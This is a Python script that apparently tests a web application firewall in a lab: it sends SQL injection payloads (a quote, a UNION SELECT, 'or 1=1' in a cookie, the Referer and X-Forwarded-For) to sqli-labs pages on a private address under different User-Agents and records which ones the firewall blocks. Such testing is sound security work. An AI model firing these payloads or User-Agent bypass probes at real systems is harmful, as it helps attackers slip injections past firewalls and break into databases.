#!/usr/bin/env python3
"""Show how the WAF verdict changes with User-Agent for the same request.

Outputs report/ua_matrix_evidence.txt
"""
import urllib.error
import urllib.request

BASE = "http://192.168.140.172"
OUT = "/root/Desktop/baji/report/ua_matrix_evidence.txt"

UAS = {
    "curl/8.22.0": "curl/8.22.0",
    "Wget/1.21.4": "Wget/1.21.4",
    "python-requests/2.31": "python-requests/2.31.0",
    "no UA": None,
    "Chrome/120": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Firefox/121": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
}

CASES = {
    "url_quote": dict(path="/sql/sql/Less-1/", query="id=1%27"),
    "url_union": dict(path="/sql/sql/Less-1/", query="id=-1%20union%20select%201,2,3"),
    "cookie_quote": dict(path="/sql/sql/Less-20/", headers={"Cookie": "uname=1'"}),
    "referer_or": dict(method="POST", path="/sql/sql/Less-19/",
                       data="uname=Dumb&passwd=Dumb&submit=Submit",
                       headers={"Referer": "http://x/1' or 1=1-- -"}),
    "xff_classic": dict(path="/sql/sql/Less-1/", query="id=1",
                        headers={"X-Forwarded-For": "1' or 1=1-- -"}),
}


def run(path="/", query="", method="GET", data=None, headers=None, ua="curl/8.22.0"):
    url = BASE + path + (("?" + query) if query else "")
    hdrs = {"Accept": "*/*"}
    if ua is not None:
        hdrs["User-Agent"] = ua
    if headers:
        hdrs.update(headers)
    body = data.encode() if isinstance(data, str) else data
    req = urllib.request.Request(url, data=body, headers=hdrs, method=method)
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def main():
    lines = ["# UA matrix", ""]
    header = f"{'case':14}" + "".join(f"{ua:22}" for ua in UAS)
    lines.append(header)
    print(header)
    for case, kw in CASES.items():
        row = f"{case:14}"
        for ua in UAS.values():
            st, body = run(ua=ua, **kw)
            state = "403" if "Request blocked by WAF" in body else (
                "200+ERR" if "You have an error in your SQL syntax" in body else str(st))
            row += f"{state:22}"
        lines.append(row)
        print(row)
    with open(OUT, "w") as fh:
        fh.write("\n".join(lines) + "\n")
    print("\nwritten:", OUT)


if __name__ == "__main__":
    main()